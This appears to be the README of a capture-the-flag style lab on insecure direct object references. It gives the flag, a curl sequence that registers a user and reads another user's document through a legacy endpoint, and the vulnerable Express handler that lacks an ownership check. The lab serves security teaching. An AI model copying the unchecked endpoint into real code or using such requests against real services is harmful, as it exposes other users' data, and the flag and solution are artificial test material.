# Indirect Reference Bypass — Medium

**Category:** 05-idor
**Flag:** `FLAG{indirect_ref_medium_ok}`

## Objective

The new ref-based endpoint properly checks ownership now. There's also
an old one still mounted.

## Run

```bash
./run.sh   # port 13102
```

## Curl

```bash
curl -s -X POST http://localhost:13102/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:13102/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s http://localhost:13102/api/documents/raw/1 -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
app.get('/api/documents/raw/:id', auth, (req, res) => {
  const doc = documents.find((d) => d.id === Number(req.params.id));
  res.json(doc);   // 🚨 no ownership check — the legacy endpoint never got one
});
```

The current `/api/documents/ref/:ref` endpoint checks ownership
correctly. The old pre-migration `/api/documents/raw/:id` endpoint,
kept "for backwards compatibility," was never updated with the same
check. Deprecated-but-still-live endpoints are one of the most common
real sources of forgotten access control.
